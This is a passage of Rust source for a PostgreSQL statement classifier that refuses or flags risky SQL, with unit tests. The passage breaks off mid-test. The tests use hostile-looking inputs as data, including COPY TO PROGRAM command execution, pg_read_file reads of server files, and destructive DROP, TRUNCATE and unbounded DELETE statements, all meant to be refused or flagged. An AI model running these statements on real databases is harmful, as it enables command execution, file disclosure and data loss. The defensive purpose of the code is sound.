            Verdict::Refuse("LISTEN and NOTIFY are not available through this server")
        }
        "LockStmt" => {
            Verdict::Refuse("LOCK is not available; a transaction handle holds its own locks")
        }
        "AlterSystemStmt" => Verdict::Refuse("ALTER SYSTEM changes the server configuration"),
        "CreateSubscriptionStmt" | "AlterSubscriptionStmt" | "DropSubscriptionStmt" => {
            Verdict::Refuse("subscriptions open a connection from the database host")
        }
        "CreateForeignServerStmt"
        | "AlterForeignServerStmt"
        | "CreateFdwStmt"
        | "AlterFdwStmt"
        | "CreateUserMappingStmt"
        | "AlterUserMappingStmt"
        | "DropUserMappingStmt"
        | "ImportForeignSchemaStmt"
        | "CreateForeignTableStmt" => {
            Verdict::Refuse("foreign data access reaches outside the database")
        }
        "RawStmt" => Verdict::Class(Read),
        _ => Verdict::Refuse("a statement kind this server does not run"),
    }
}

fn explain_analyzes(body: &Value) -> bool {
    body.get("options")
        .and_then(Value::as_array)
        .is_some_and(|options| {
            options.iter().any(|option| {
                let name = option
                    .pointer("/node/DefElem/defname")
                    .and_then(Value::as_str)
                    .unwrap_or_default();
                let argument = option.pointer("/node/DefElem/arg");
                name.eq_ignore_ascii_case("analyze") && !argument_is_false(argument)
            })
        })
}

fn copy_details(child: &Value) -> CopyDetails {
    CopyDetails {
        is_program: child
            .get("is_program")
            .and_then(Value::as_bool)
            .unwrap_or(false),
        is_from: child
            .get("is_from")
            .and_then(Value::as_bool)
            .unwrap_or(false),
        filename: child
            .get("filename")
            .and_then(Value::as_str)
            .unwrap_or_default()
            .to_owned(),
    }
}

fn argument_is_false(argument: Option<&Value>) -> bool {
    let Some(argument) = argument else {
        return false;
    };
    let text = argument
        .pointer("/node/String/sval")
        .and_then(Value::as_str)
        .or_else(|| {
            argument
                .pointer("/node/AConst/val/Sval/sval")
                .and_then(Value::as_str)
        })
        .unwrap_or_default();
    matches!(
        text.to_ascii_lowercase().as_str(),
        "false" | "off" | "0" | "no" | "f"
    ) || argument
        .pointer("/node/AConst/val/Boolval/boolval")
        .and_then(Value::as_bool)
        .is_some_and(|flag_value| !flag_value)
        || argument
            .pointer("/node/Integer/ival")
            .and_then(Value::as_i64)
            .is_some_and(|integer| integer == 0)
}

fn walk(node: &Value, found: &mut Findings) {
    match node {
        Value::Object(object) => {
            if let (Some(Value::String(relname)), Some(Value::String(schemaname))) =
                (object.get("relname"), object.get("schemaname"))
            {
                found.relations.push(RelationName {
                    schema: (!schemaname.is_empty()).then(|| schemaname.clone()),
                    name: relname.clone(),
                });
            }
            for (key, child) in object {
                if key == "DefElem"
                    && matches!(
                        child.get("defname").and_then(Value::as_str),
                        Some("set" | "reset")
                    )
                {
                    continue;
                }
                record_key(key, child, found);
                if key.ends_with("Stmt") && child.is_object() {
                    found.statement_kinds.push(key.clone());
                }
                if key == "returning_clause"
                    && child
                        .get("exprs")
                        .and_then(Value::as_array)
                        .is_some_and(|nodes| !nodes.is_empty())
                {
                    found.is_returning = true;
                }
                walk(child, found);
            }
        }
        Value::Array(nodes) => {
            for node in nodes {
                walk(node, found);
            }
        }
        _ => {}
    }
}

fn record_key(key: &str, child: &Value, found: &mut Findings) {
    match key {
        "FuncCall" => push_function(found, child.get("funcname")),
        "ColumnRef" => {
            let names = strings(child.get("fields"));
            if names.len() > 1 {
                push_dotted_call(found, names.last());
            }
        }
        "AIndirection" => {
            for name in strings(child.get("indirection")) {
                push_dotted_call(found, Some(&name));
            }
        }
        "CallStmt" => {
            if let Some(funccall) = child.get("funccall") {
                push_function(found, funccall.get("funcname"));
            }
        }
        "TypeCast" => push_function(found, child.pointer("/type_name/names")),
        "AExpr" => push_function(found, child.get("name")),
        "CommonTableExpr" => {
            if let Some(name) = child.get("ctename").and_then(Value::as_str) {
                found.cte_names.push(name.to_owned());
            }
        }
        "CopyStmt" => {
            let details = copy_details(child);
            if details.is_from {
                push_write_target(child, found);
            }
            found.copies.push(details);
        }
        "InsertStmt" | "UpdateStmt" | "DeleteStmt" | "MergeStmt" => {
            push_write_target(child, found);
            record_statement_key(key, child, found);
        }
        "CreateTrigStmt" => push_function(found, child.get("funcname")),
        "CreateEnumStmt" => push_schema_of(found, strings(child.get("type_name"))),
        "CommentStmt" => {
            let object_type = child.get("objtype").and_then(Value::as_i64);
            push_object_schema(found, object_type, child.get("object"));
        }
        "GrantStmt" => record_grant(child, found),
        "CreateExtensionStmt" => {
            for option in child
                .get("options")
                .and_then(Value::as_array)
                .into_iter()
                .flatten()
            {
                if option
                    .pointer("/node/DefElem/defname")
                    .and_then(Value::as_str)
                    == Some("schema")
                    && let Some(schema) = option
                        .pointer("/node/DefElem/arg/node/String/sval")
                        .and_then(Value::as_str)
                {
                    found.schemas.push(schema.to_owned());
                }
            }
        }
        "CreateFunctionStmt" | "AlterFunctionStmt" => {
            record_function_name(child, found);
            let bodies = child
                .get("options")
                .and_then(Value::as_array)
                .into_iter()
                .flatten()
                .filter_map(|option| option.pointer("/node/DefElem"))
                .filter(|option| option.get("defname").and_then(Value::as_str) == Some("as"))
                .flat_map(|option| strings(option.pointer("/arg/node/List/items")));
            found.routine_bodies.extend(bodies);
        }
        "RenameStmt" => {
            let text = |path: &str| {
                child
                    .pointer(path)
                    .and_then(Value::as_str)
                    .filter(|text| !text.is_empty())
            };
            if text("/relation/relname").is_some()
                && text("/subname").is_none()
                && let Some(name) = text("/newname")
            {
                found.relations.push(RelationName {
                    schema: text("/relation/schemaname").map(str::to_owned),
                    name: name.to_owned(),
                });
            }
        }
        _ => record_statement_key(key, child, found),
    }
}

fn push_write_target(statement: &Value, found: &mut Findings) {
    let text = |key: &str| {
        statement
            .get("relation")
            .and_then(|relation| relation.get(key))
            .and_then(Value::as_str)
            .unwrap_or_default()
            .to_owned()
    };
    found.write_targets.push(RelationName {
        schema: Some(text("schemaname")).filter(|schema| !schema.is_empty()),
        name: text("relname"),
    });
}

const OBJECT_SCHEMA: i64 = pg_query::protobuf::ObjectType::ObjectSchema as i64;
const GRANT_ALL_IN_SCHEMA: i64 = pg_query::protobuf::GrantTargetType::AclTargetAllInSchema as i64;
const OBJECTS_NAMED_UNDER_A_TABLE: [i64; 5] = [
    pg_query::protobuf::ObjectType::ObjectColumn as i64,
    pg_query::protobuf::ObjectType::ObjectTabconstraint as i64,
    pg_query::protobuf::ObjectType::ObjectTrigger as i64,
    pg_query::protobuf::ObjectType::ObjectPolicy as i64,
    pg_query::protobuf::ObjectType::ObjectRule as i64,
];

fn push_schema_of(found: &mut Findings, mut parts: Vec<String>) {
    parts.pop();
    found.schemas.extend(parts.pop());
}

fn push_object_schema(found: &mut Findings, object_type: Option<i64>, object: Option<&Value>) {
    let Some(object) = object else {
        return;
    };
    if object_type == Some(OBJECT_SCHEMA) {
        found.schemas.extend(
            object
                .pointer("/node/String/sval")
                .and_then(Value::as_str)
                .map(str::to_owned),
        );
        return;
    }
    let mut parts = strings(
        object
            .pointer("/node/List/items")
            .or_else(|| object.pointer("/node/ObjectWithArgs/objname"))
            .or_else(|| object.pointer("/node/TypeName/names")),
    );
    if object_type.is_some_and(|kind| OBJECTS_NAMED_UNDER_A_TABLE.contains(&kind)) {
        parts.pop();
    }
    push_schema_of(found, parts);
}

fn record_grant(child: &Value, found: &mut Findings) {
    let covers_schemas = child.get("targtype").and_then(Value::as_i64) == Some(GRANT_ALL_IN_SCHEMA);
    let object_type = if covers_schemas {
        Some(OBJECT_SCHEMA)
    } else {
        child.get("objtype").and_then(Value::as_i64)
    };
    for object in child
        .get("objects")
        .and_then(Value::as_array)
        .into_iter()
        .flatten()
    {
        push_object_schema(found, object_type, Some(object));
    }
}

fn record_function_name(child: &Value, found: &mut Findings) {
    let names = child
        .get("funcname")
        .or_else(|| child.pointer("/func/objname"));
    if name_contains_dot(names) {
        found.has_dotted_name = true;
    } else if let Some(name) = dotted_name(names)
        && let Some(relation) = split_qualified(&name)
    {
        found.relations.push(relation);
    }
}

fn record_statement_key(key: &str, child: &Value, found: &mut Findings) {
    match key {
        "IndexStmt" | "ReindexStmt" => {
            if child
                .get("concurrent")
                .and_then(Value::as_bool)
                .unwrap_or(false)
                || child.pointer("/params").is_some()
            {
                found.is_outside_transaction = true;
            }
        }
        "VacuumStmt"
        | "CreatedbStmt"
        | "CreateTableSpaceStmt"
        | "DropTableSpaceStmt"
        | "AlterSystemStmt"
        | "CreateSubscriptionStmt" => {
            found.is_outside_transaction = true;
        }
        _ => record_destructive_key(key, child, found),
    }
}

fn record_destructive_key(key: &str, child: &Value, found: &mut Findings) {
    match key {
        "DropStmt" => {
            note_destructive(found, "DROP removes an object");
            for object_name in child
                .get("objects")
                .and_then(Value::as_array)
                .into_iter()
                .flatten()
            {
                if let Some(name) = dropped_name(child, object_name) {
                    found.relations.push(name);
                }
            }
        }
        "TruncateStmt" => note_destructive(found, "TRUNCATE removes every row"),
        "DropdbStmt" => {
            note_destructive(found, "DROP DATABASE removes a database");
            found.is_outside_transaction = true;
        }
        "SelectStmt" => {
            if child.get("into_clause").is_some_and(|into| !into.is_null()) {
                found.statement_kinds.push("CreateTableAsStmt".to_owned());
            }
        }
        "DropRoleStmt" => note_destructive(found, "DROP ROLE removes a role"),
        "DropOwnedStmt" => {
            note_destructive(found, "DROP OWNED removes everything a role owns");
        }
        "ReassignOwnedStmt" => {
            note_destructive(
                found,
                "REASSIGN OWNED changes the owner of everything a role owns",
            );
        }
        "DeleteStmt" => {
            if where_is_absent_or_constant(child) {
                note_destructive(
                    found,
                    "DELETE without a narrowing WHERE clause removes every row",
                );
            }
        }
        "UpdateStmt" => {
            if where_is_absent_or_constant(child) {
                note_destructive(
                    found,
                    "UPDATE without a narrowing WHERE clause changes every row",
                );
            }
        }
        "MergeStmt" => {
            if merge_matches_every_row(child) && merge_has_mutating_clause(child) {
                note_destructive(
                    found,
                    "MERGE with no narrowing ON condition updates or deletes every matched row",
                );
            }
        }
        "AlterTableCmd" => {
            if let Some(reason) = destructive_alter(child) {
                note_destructive(found, reason);
            }
        }
        "CreatePublicationStmt" => {
            if child.get("for_all_tables").and_then(Value::as_bool) == Some(true) {
                note_destructive(
                    found,
                    "CREATE PUBLICATION FOR ALL TABLES publishes every table in every schema, including tables created later, and UPDATE and DELETE then fail on any published table without a replica identity",
                );
            }
        }
        "AlterPublicationStmt" => match child.get("action").and_then(Value::as_i64) {
            Some(PUBLICATION_DROP_OBJECTS) => note_destructive(
                found,
                "ALTER PUBLICATION DROP TABLE stops replicating the named tables",
            ),
            Some(PUBLICATION_SET_OBJECTS) => note_destructive(
                found,
                "ALTER PUBLICATION SET TABLE replaces the whole table list; any table left out stops replicating",
            ),
            _ => {}
        },
        _ => {}
    }
}

fn note_destructive(found: &mut Findings, reason: &str) {
    if found.destructive_reason.is_none() {
        found.destructive_reason = Some(reason.to_owned());
    }
}

const DOTTED_NAME_REFUSAL: &str = "a quoted identifier that contains a dot cannot be checked against the served schema, so it is refused";

fn push_function(found: &mut Findings, names: Option<&Value>) {
    if name_contains_dot(names) {
        found.has_dotted_name = true;
        return;
    }
    if let Some(name) = dotted_name(names) {
        found.functions.push(name);
    }
}

fn push_dotted_call(found: &mut Findings, name: Option<&String>) {
    found
        .functions
        .extend(name.filter(|name| effect_of(name).is_some()).cloned());
}

fn name_contains_dot(node: Option<&Value>) -> bool {
    node.and_then(Value::as_array).is_some_and(|parts| {
        parts.iter().any(|part| {
            part.pointer("/node/String/sval")
                .and_then(Value::as_str)
                .is_some_and(|text| text.contains('.'))
        })
    })
}

fn dotted_name(node: Option<&Value>) -> Option<String> {
    let parts = node?.as_array()?;
    let parts: Vec<&str> = parts
        .iter()
        .filter_map(|node| node.pointer("/node/String/sval").and_then(Value::as_str))
        .collect();
    (!parts.is_empty()).then(|| parts.join("."))
}

fn dropped_name(statement: &Value, object: &Value) -> Option<RelationName> {
    let is_under_a_table = statement
        .get("remove_type")
        .and_then(Value::as_i64)
        .is_some_and(|kind| OBJECTS_NAMED_UNDER_A_TABLE.contains(&kind));
    if !is_under_a_table {
        return qualified_name(object);
    }
    let mut parts = strings(object.pointer("/node/List/items"));
    parts.pop();
    let name = parts.pop()?;
    Some(RelationName {
        schema: parts.pop(),
        name,
    })
}

fn qualified_name(node: &Value) -> Option<RelationName> {
    if let Some(list) = node.pointer("/node/List/items") {
        let joined = dotted_name(Some(list))?;
        return split_qualified(&joined);
    }
    if let Some(objname) = node.pointer("/node/ObjectWithArgs/objname") {
        let joined = dotted_name(Some(objname))?;
        return split_qualified(&joined);
    }
    if let Some(name) = node.pointer("/node/String/sval").and_then(Value::as_str) {
        return Some(RelationName {
            schema: None,
            name: name.to_owned(),
        });
    }
    None
}

fn split_qualified(joined: &str) -> Option<RelationName> {
    let mut parts: Vec<&str> = joined.split('.').collect();
    let name = parts.pop()?.to_owned();
    let schema = parts.pop().map(str::to_owned);
    Some(RelationName { schema, name })
}

fn where_is_absent_or_constant(statement: &Value) -> bool {
    match statement.get("where_clause") {
        None | Some(Value::Null) => true,
        Some(clause) => matches_every_row(clause),
    }
}

fn merge_matches_every_row(statement: &Value) -> bool {
    match statement.get("join_condition") {
        None | Some(Value::Null) => true,
        Some(condition) => matches_every_row(condition),
    }
}

const BOOL_AND: i64 = 1;
const BOOL_OR: i64 = 2;
const EXPRESSION_OPERATOR: i64 = 1;
const EXPRESSION_NOT_DISTINCT: i64 = 5;

fn matches_every_row(node: &Value) -> bool {
    if names_no_column(node) {
        return true;
    }
    if let Some(expr) = node.pointer("/node/BoolExpr") {
        let args = expr
            .get("args")
            .and_then(Value::as_array)
            .map(Vec::as_slice)
            .unwrap_or_default();
        return match expr.get("boolop").and_then(Value::as_i64) {
            Some(BOOL_OR) => args.iter().any(matches_every_row),
            Some(BOOL_AND) => !args.is_empty() && args.iter().all(matches_every_row),
            _ => false,
        };
    }
    if let Some(expr) = node.pointer("/node/AExpr") {
        let operator = expr
            .pointer("/name/0/node/String/sval")
            .and_then(Value::as_str);
        let self_comparison = match expr.get("kind").and_then(Value::as_i64) {
            Some(EXPRESSION_NOT_DISTINCT) => true,
            Some(EXPRESSION_OPERATOR) => matches!(operator, Some("=" | "<=" | ">=")),
            _ => false,
        };
        let left = expr.pointer("/lexpr/node/ColumnRef/fields");
        let right = expr.pointer("/rexpr/node/ColumnRef/fields");
        return self_comparison && left.is_some() && left == right;
    }
    false
}

const MERGE_COMMAND_UPDATE: i64 = 3;
const MERGE_COMMAND_DELETE: i64 = 5;

fn merge_has_mutating_clause(statement: &Value) -> bool {
    statement
        .get("merge_when_clauses")
        .and_then(Value::as_array)
        .into_iter()
        .flatten()
        .filter_map(|clause| clause.pointer("/node/MergeWhenClause"))
        .any(|clause| {
            matches!(
                clause.get("command_type").and_then(Value::as_i64),
                Some(MERGE_COMMAND_UPDATE | MERGE_COMMAND_DELETE)
            )
        })
}

fn names_no_column(node: &Value) -> bool {
    !contains_key(node, "ColumnRef") && !contains_key(node, "CurrentOfExpr")
}

fn destructive_alter(command: &Value) -> Option<&'static str> {
    let subtype = command.get("subtype").and_then(Value::as_i64)?;
    match subtype {
        ALTER_DROP_COLUMN => Some("ALTER TABLE ... DROP COLUMN removes a column and its data"),
        ALTER_DROP_CONSTRAINT => Some("ALTER TABLE ... DROP CONSTRAINT removes a constraint"),
        ALTER_COLUMN_TYPE => command
            .pointer("/def/node/ColumnDef/raw_default")
            .filter(|using| !using.is_null())
            .map(|_| "ALTER TABLE ... TYPE ... USING rewrites a column's data"),
        ALTER_SET_UNLOGGED => Some("ALTER TABLE ... SET UNLOGGED drops crash safety for the table"),
        ALTER_DISABLE_ROW_SECURITY => {
            Some("ALTER TABLE ... DISABLE ROW LEVEL SECURITY removes a row access boundary")
        }
        ALTER_NO_FORCE_ROW_SECURITY => Some(
            "ALTER TABLE ... NO FORCE ROW LEVEL SECURITY stops applying the policy to the owner",
        ),
        ALTER_DETACH_PARTITION | ALTER_DETACH_PARTITION_FINALIZE => {
            Some("ALTER TABLE ... DETACH PARTITION removes a partition from the table")
        }
        _ => None,
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::error::ErrorId;

    const SCOPE: SchemaScope<'static> = SchemaScope {
        schema: "app",
        require_qualified_names: false,
    };

    fn classify_ok(sql: &str) -> Classification {
        classify(sql).unwrap_or_else(|error| panic!("{sql}: {error}"))
    }

    fn refused(sql: &str, mode: Mode) -> String {
        match classify(sql) {
            Ok(classification) => match authorize(&classification, mode, &SCOPE) {
                Ok(()) => panic!("{sql} was allowed in {mode}"),
                Err(error) => {
                    assert_eq!(error.exit_class(), crate::error::ExitClass::Refused);
                    error.to_string()
                }
            },
            Err(error) => {
                assert!(
                    matches!(
                        error.id(),
                        ErrorId::StatementMultiple | ErrorId::StatementUnparsable
                    ),
                    "{sql}: {error}"
                );
                error.to_string()
            }
        }
    }

    fn allowed(sql: &str, mode: Mode) -> Classification {
        let classification = classify_ok(sql);
        authorize(&classification, mode, &SCOPE).unwrap_or_else(|error| panic!("{sql}: {error}"));
        classification
    }

    #[test]
    fn a_security_definer_function_s_own_set_clause_is_not_a_refused_set_statement() {
        let classification = allowed(
            "CREATE FUNCTION app.f() RETURNS int LANGUAGE sql SECURITY DEFINER \
             SET search_path = app, pg_temp AS $$ SELECT 1 $$",
            Mode::ReadWrite,
        );
        assert!(classification.refusals.is_empty(), "{classification:?}");
        assert_eq!(classification.kind, "CreateFunctionStmt");
    }

    #[test]
    fn one_statement_counts_as_one() {
        assert_eq!(statement_count("SELECT 1").unwrap(), 1);
        assert_eq!(statement_count("SELECT 1;").unwrap(), 1);
    }

    #[test]
    fn a_batch_is_counted_by_the_parser_and_not_by_semicolons() {
        assert_eq!(statement_count("SELECT 1; DROP TABLE t").unwrap(), 2);
        assert_eq!(statement_count("SELECT ';'; SELECT 2").unwrap(), 2);
        assert_eq!(statement_count("SELECT $$a;b$$").unwrap(), 1);
    }

    #[test]
    fn an_empty_input_holds_no_statement() {
        assert_eq!(statement_count("").unwrap(), 0);
        assert_eq!(
            classify("   \n").unwrap_err().id(),
            ErrorId::StatementUnparsable
        );
    }

    #[test]
    fn a_statement_the_parser_refuses_is_reported_with_its_reason() {
        let error = statement_count("SELECT FROM WHERE").unwrap_err();
        assert_eq!(error.id(), ErrorId::StatementUnparsable);
        assert!(error.to_string().contains("syntax error"), "{error}");
    }

    #[test]
    fn a_plain_select_is_a_read_with_its_relations_and_fingerprint() {
        let classification = allowed("SELECT id, name FROM orders WHERE id = 5", Mode::ReadOnly);
        assert_eq!(classification.class, StatementClass::Read);
        assert_eq!(classification.kind, "SelectStmt");
        assert_eq!(classification.relations.len(), 1);
        assert_eq!(classification.relations[0].name, "orders");
        assert_eq!(classification.relations[0].schema, None);
        assert_eq!(classification.fingerprint.len(), 16);
        assert_eq!(
            classification.normalized,
            "SELECT id, name FROM orders WHERE id = $1"
        );
        assert!(classification.destructive_reason.is_none());
    }

    #[test]
    fn reads_of_the_catalogs_and_the_scoped_schema_are_allowed() {
        allowed("SELECT relname FROM pg_catalog.pg_class", Mode::ReadOnly);
        allowed("SELECT * FROM information_schema.columns", Mode::ReadOnly);
        allowed("SELECT * FROM app.orders", Mode::ReadOnly);
        allowed("SHOW search_path", Mode::ReadOnly);
        allowed("EXPLAIN SELECT * FROM orders", Mode::ReadOnly);
        allowed(
            "EXPLAIN (ANALYZE, BUFFERS) SELECT * FROM orders",
            Mode::ReadOnly,
        );
        allowed("COPY orders TO STDOUT", Mode::ReadOnly);
        allowed("EXPLAIN SELECT * FROM orders FOR UPDATE", Mode::ReadOnly);
    }

    #[test]
    fn row_locks_and_transaction_locks_are_writes_that_still_need_reads() {
        for sql in [
            "SELECT * FROM orders FOR UPDATE",
            "SELECT * FROM orders FOR SHARE SKIP LOCKED",
            "SELECT * FROM (SELECT * FROM orders FOR NO KEY UPDATE) AS locked",
            "SELECT pg_advisory_xact_lock(1)",
            "SELECT pg_try_advisory_xact_lock_shared(1, 2)",
        ] {
            refused(sql, Mode::ReadOnly);
            let message = refused(sql, Mode::WriteOnly);
            assert!(message.contains("returns table rows"), "{sql}: {message}");
            let classification = allowed(sql, Mode::ReadWrite);
            assert_eq!(classification.class, StatementClass::Write, "{sql}");
        }
    }

    #[test]
    fn write_only_mode_refuses_a_select_that_also_writes() {
        for sql in [
            "WITH d AS (DELETE FROM orders WHERE id = 1 RETURNING *) SELECT * FROM d",
            "SELECT pg_stat_reset(), * FROM orders",
        ] {
            let message = refused(sql, Mode::WriteOnly);
            assert!(message.contains("returns table rows"), "{sql}: {message}");
        }
    }

    #[test]
    fn the_bypass_corpus_is_refused_in_read_only_mode() {
        let corpus = BYPASS_CORPUS;
        assert!(corpus.len() >= 40);
        for sql in corpus {
            let message = refused(sql, Mode::ReadOnly);
            assert!(!message.is_empty());
        }
    }

    #[test]
    fn notify_and_advisory_lock_functions_are_refused_in_every_mode() {
        for sql in [
            "SELECT pg_notify('chan', 'x')",
            "SELECT pg_advisory_lock(1)",
            "SELECT PG_CATALOG.PG_TRY_ADVISORY_LOCK(1, 2)",
            "SELECT pg_advisory_unlock_all()",
        ] {
            for mode in [Mode::ReadOnly, Mode::WriteOnly, Mode::ReadWrite] {
                let message = refused(sql, mode);
                assert!(message.contains("advisory lock"), "{sql}: {message}");
            }
        }
    }

    #[test]
    fn statistics_resets_are_writes_refused_in_read_only_mode() {
        for sql in [
            "SELECT pg_stat_reset()",
            "SELECT pg_stat_reset_shared('io')",
            "SELECT pg_stat_statements_reset()",
        ] {
            refused(sql, Mode::ReadOnly);
            let classification = allowed(sql, Mode::ReadWrite);
            assert_eq!(classification.class, StatementClass::Write, "{sql}");
        }
    }

    #[test]
    fn write_only_mode_refuses_reads_and_allows_writes_with_returning() {
        refused("SELECT * FROM orders", Mode::WriteOnly);
        refused("SHOW search_path", Mode::WriteOnly);
        refused("COPY orders TO STDOUT", Mode::WriteOnly);
        refused("EXPLAIN SELECT 1", Mode::WriteOnly);
        let insert = allowed(
            "INSERT INTO orders (a) VALUES (1) RETURNING id",
            Mode::WriteOnly,
        );
        assert_eq!(insert.class, StatementClass::Write);
        assert!(insert.returning);
        assert!(insert.destructive_reason.is_none());
        allowed("UPDATE orders SET a = 2 WHERE id = 1", Mode::WriteOnly);
        allowed("DELETE FROM orders WHERE id = 1", Mode::WriteOnly);
        allowed("COPY orders FROM STDIN", Mode::WriteOnly);
        allowed(
            "MERGE INTO orders o USING src s ON o.id = s.id WHEN MATCHED THEN UPDATE SET a = s.a",
            Mode::WriteOnly,
        );
    }

    #[test]
    fn read_write_mode_allows_everything_but_the_always_refused_shapes() {
        allowed("SELECT * FROM orders", Mode::ReadWrite);
        allowed("DELETE FROM orders WHERE id = 1", Mode::ReadWrite);
        allowed("CREATE TABLE t (a int)", Mode::ReadWrite);
        allowed("VACUUM orders", Mode::ReadWrite);
        allowed("CALL do_thing()", Mode::ReadWrite);
        allowed("GRANT SELECT ON orders TO r", Mode::ReadWrite);
        allowed(
            "EXPLAIN ANALYZE DELETE FROM orders WHERE id = 1",
            Mode::ReadWrite,
        );
        for sql in [
            "SET search_path TO other",
            "BEGIN",
            "COPY orders TO PROGRAM 'id'",
            "SELECT pg_read_file('x')",
            "ALTER SYSTEM SET work_mem = '1GB'",
            "SELECT * FROM other.customers",
            "LISTEN chan",
            "LOCK TABLE orders",
            "PREPARE p AS SELECT 1",
        ] {
            refused(sql, Mode::ReadWrite);
        }
    }

    #[test]
    fn cascade_drops_name_what_they_target() {
        let tables = classify_ok("DROP TABLE app.orders, items CASCADE");
        assert_eq!(
            tables.cascade_targets,
            [
                CascadeTarget {
                    kind: "table",
                    names: vec!["app".to_owned(), "orders".to_owned()],
                    args: None,
                    missing_ok: false,
                },
                CascadeTarget {
                    kind: "table",
                    names: vec!["items".to_owned()],
                    args: None,
                    missing_ok: false,
                },
            ]
        );
        let function = classify_ok("DROP FUNCTION IF EXISTS app.f(int, text[]) CASCADE");
        assert_eq!(function.cascade_targets[0].kind, "function");
        assert_eq!(
            function.cascade_targets[0].args,
            Some(vec!["pg_catalog.int4".to_owned(), "text[]".to_owned()])
        );
        assert!(function.cascade_targets[0].missing_ok);
        let unspecified = classify_ok("DROP FUNCTION app.f CASCADE");
        assert_eq!(unspecified.cascade_targets[0].args, None);
        let column = classify_ok("ALTER TABLE app.orders DROP COLUMN note CASCADE");
        assert_eq!(column.cascade_targets[0].kind, "table column");
        assert_eq!(column.cascade_targets[0].names, ["app", "orders", "note"]);
        assert!(classify_ok("DROP TABLE orders").cascade_targets.is_empty());
        assert!(
            classify_ok("ALTER TABLE orders DROP COLUMN note")
                .cascade_targets
                .is_empty()
        );
        let unknown = classify_ok("DROP TEXT SEARCH PARSER p CASCADE");
        assert!(
            unknown.refusals.iter().any(|rule| rule.contains("CASCADE")),
            "{:?}",
            unknown.refusals
        );
    }

    #[test]
    fn a_narrowing_predicate_is_not_mistaken_for_every_row() {
        for sql in [
            "DELETE FROM orders WHERE id = 1",
            "DELETE FROM orders WHERE id = 1 AND 1 = 1",
            "DELETE FROM orders WHERE id::text = '5'",
            "UPDATE orders SET a = 1 WHERE id = parent_id",
            "UPDATE orders SET a = 1 WHERE id <> id",
            "DELETE FROM orders WHERE id = 1 OR id = 2",
        ] {
            let classification = allowed(sql, Mode::ReadWrite);
            assert!(
                classification.destructive_reason.is_none(),
                "{sql}: {:?}",
                classification.destructive_reason
            );
        }
    }

    #[test]
    fn destructive_shapes_are_flagged_with_their_reason() {
        for (sql, expected) in [
            ("DROP TABLE orders", "DROP"),
            ("TRUNCATE orders", "TRUNCATE"),
            ("DELETE FROM orders", "DELETE without"),
            ("DELETE FROM orders WHERE true", "DELETE without"),
            ("DELETE FROM orders WHERE 1 = 1", "DELETE without"),
            ("UPDATE orders SET a = 1", "UPDATE without"),
            ("UPDATE orders SET a = 1 WHERE 'x' = 'x'", "UPDATE without"),
            ("CREATE PUBLICATION p FOR ALL TABLES", "FOR ALL TABLES"),
            ("DELETE FROM orders WHERE true OR id = 1", "DELETE without"),
            ("DELETE FROM orders WHERE id = id", "DELETE without"),
            (
                "DELETE FROM orders WHERE id IS NOT DISTINCT FROM id",
                "DELETE without",
            ),
            (
                "UPDATE orders SET a = 1 WHERE (id = 1 OR 2 = 2) AND a = a",
                "UPDATE without",
            ),
            ("DELETE FROM orders WHERE '1'::int = 1", "DELETE without"),
            ("ALTER TABLE orders DROP COLUMN a", "DROP COLUMN"),
            ("ALTER TABLE orders DROP CONSTRAINT c", "DROP CONSTRAINT"),
            ("ALTER TABLE orders DETACH PARTITION p", "DETACH PARTITION"),
            (
                "ALTER TABLE orders ALTER COLUMN a TYPE int USING a::int",
                "USING",
            ),
            ("ALTER TABLE orders SET UNLOGGED", "UNLOGGED"),
            ("DELETE FROM orders WHERE length('a') = 1", "DELETE without"),
            (
                "UPDATE orders SET a = 1 WHERE EXISTS (SELECT 1)",
                "UPDATE without",
            ),
            ("DELETE FROM orders WHERE random() < 2", "DELETE without"),
            ("DROP DATABASE d", "DROP DATABASE"),
            ("DROP ROLE r", "DROP ROLE"),
            ("DROP OWNED BY r", "DROP OWNED"),
            (
                "MERGE INTO orders USING src ON true WHEN MATCHED THEN DELETE",
                "MERGE with no narrowing ON",
            ),
            (
                "MERGE INTO orders USING src ON 1 = 1 WHEN MATCHED THEN UPDATE SET a = 1",
                "MERGE with no narrowing ON",
            ),
        ] {
            let classification = classify_ok(sql);
            let reason = classification
                .destructive_reason
                .unwrap_or_else(|| panic!("{sql} was not flagged"));
            assert!(reason.contains(expected), "{sql}: {reason}");
        }
        for sql in [
            "DELETE FROM orders WHERE id = 1",
            "UPDATE orders SET a = 1 WHERE id > 5",
            "ALTER TABLE orders ADD COLUMN b int",
            "ALTER TABLE orders ALTER COLUMN a TYPE bigint",
            "INSERT INTO orders VALUES (1)",
            "CREATE TABLE t (a int)",
            "MERGE INTO orders o USING src s ON o.id = s.id WHEN MATCHED THEN DELETE",
            "MERGE INTO orders o USING src s ON o.id = s.id WHEN NOT MATCHED THEN INSERT (id) VALUES (s.id)",
            "MERGE INTO orders o USING src s ON true WHEN NOT MATCHED THEN INSERT (id) VALUES (s.id)",
        ] {
            assert!(
                classify_ok(sql).destructive_reason.is_none(),
                "{sql} was flagged"
            );
        }
    }

    #[test]
    fn maintenance_statements_carry_no_destructive_reason_of_their_own() {
        for sql in [
            "VACUUM orders",
            "VACUUM (FULL) orders",
            "ANALYZE orders",
            "ANALYZE orders (a, b)",
            "REINDEX INDEX orders_pkey",
            "REINDEX TABLE orders",
            "REINDEX SCHEMA app",
            "REINDEX TABLE CONCURRENTLY orders",
            "REFRESH MATERIALIZED VIEW mv WITH DATA",
            "REFRESH MATERIALIZED VIEW CONCURRENTLY mv WITH DATA",
            "REFRESH MATERIALIZED VIEW mv WITH NO DATA",
            "CHECKPOINT",
        ] {
            let classification = classify_ok(sql);
            assert_eq!(classification.class, StatementClass::Maintenance, "{sql}");
            assert!(
                classification.destructive_reason.is_none(),
                "{sql} was flagged: {:?}",
                classification.destructive_reason
            );
        }
    }

    #[test]
    fn a_quoted_name_with_a_dot_is_refused_because_the_schema_cannot_be_checked() {
        let message = refused("SELECT other.\"app.f\"()", Mode::ReadOnly);
        assert!(message.contains("contains a dot"), "{message}");
    }

    #[test]
    fn a_function_that_writes_is_a_write_statement_not_a_read() {
        let classification = classify_ok("SELECT pg_logical_emit_message(false, 'x', 'y')");
        assert_eq!(classification.class, StatementClass::Write);
        let classification = classify_ok("SELECT lo_unlink(1)");
        assert_eq!(classification.class, StatementClass::Write);
    }

    #[test]
    fn a_procedural_body_the_classifier_cannot_see_inside_is_always_flagged() {
        for sql in [
            "DO $$ BEGIN DELETE FROM other_schema.customers; END $$",
            "CALL app.some_procedure()",
            "CREATE FUNCTION app.f() RETURNS int LANGUAGE sql AS $$ SELECT 1 $$",
        ] {
